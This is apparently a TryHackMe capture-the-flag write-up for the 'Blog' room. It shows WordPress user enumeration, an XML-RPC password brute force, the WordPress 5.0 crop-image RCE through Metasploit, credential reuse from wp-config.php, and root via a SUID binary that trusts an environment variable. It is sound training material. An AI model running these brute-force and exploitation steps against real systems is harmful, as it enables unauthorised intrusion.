# Blog (TryHackMe)

WordPress login brute-forced through XML-RPC, an RCE in WordPress 5.0, then a custom SUID binary reversed in Ghidra.

| | |
|---|---|
| Room | [tryhackme.com/room/blog](https://tryhackme.com/room/blog) |
| Difficulty | Medium |
| Date | 2025-10-21 |
| Techniques | wpscan enumeration, XML-RPC password brute force, WordPress 5.0 crop-image RCE, credential reuse from `wp-config.php`, Ghidra reverse engineering, environment-variable SUID abuse |

---

## Recon

```text
PORT    STATE SERVICE     VERSION
22/tcp  open  ssh         OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
80/tcp  open  http        Apache httpd 2.4.29 ((Ubuntu))
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 4.7.6-Ubuntu (workgroup: WORKGROUP)
```

The web server runs WordPress. Enumerate it:

```bash
wpscan --url http://blog.thm --enumerate u,vp,vt
```

| Finding | Value |
|---|---|
| Users | `kwheel`, `bjoel` |
| WordPress version | 5.0 |
| Theme | twentytwenty |
| Uploads directory | browsable at `/wp-content/uploads/` |
| Other paths | `/admin` |
| XML-RPC | enabled at `/xmlrpc.php` |

## Foothold

With XML-RPC on, wpscan can brute-force logins through it. Put the two users in `users.txt`:

```bash
wpscan --url http://blog.thm/ --passwords /usr/share/wordlists/rockyou.txt --usernames users.txt
```

That cracks a login for `kwheel`. WordPress 5.0 with a valid login is open to an authenticated crop-image RCE, which gives a shell as `www-data`.

Stabilize the shell:

```bash
python -c 'import pty; pty.spawn("/bin/bash")'
```

`wp-config.php` holds the MySQL user and password, and shows the database only listens on localhost. Logging in to MySQL with them, the `wp_users` table has the password hash for `bjoel`.

## Where I got stuck

I tried cracking that hash with hashcat and got nothing. Then I spent about 5 hours looking for a privesc path and found nothing worth noting. So I looked up how to finish the room, and worked through it to learn the method.

## Privilege escalation

1. Get the same foothold through Metasploit with `exploit/multi/http/wp_crop_rce`, for a Meterpreter session.
2. Look for SUID binaries. One doesn't belong there: `/usr/sbin/checker`.
3. Download it with Meterpreter and open it in Ghidra. This was my first time using Ghidra.

The decompiled `main`:

```c
pcVar1 = getenv("admin");
if (pcVar1 == (char *)0x0) {
    puts("Not an Admin");
} else {
    setuid(0);
    system("/bin/bash");
}
```

The binary only checks whether an `admin` environment variable exists. Its value doesn't matter. So:

```bash
export admin="kwheel"
/usr/sbin/checker
```

That gives a root shell. Then find the flags:

```bash
find / -name user.txt 2>/dev/null
find / -name root.txt 2>/dev/null
```

## What I learned

- XML-RPC on WordPress means you can brute-force logins.
- Any password in `wp-config.php` is worth trying everywhere else.
- A SUID binary that isn't part of the standard system is the first thing to reverse.
- Reading the decompiled code in Ghidra showed exactly what the binary checked, faster than guessing.

The flags and the room's passwords are redacted so the room isn't spoiled.
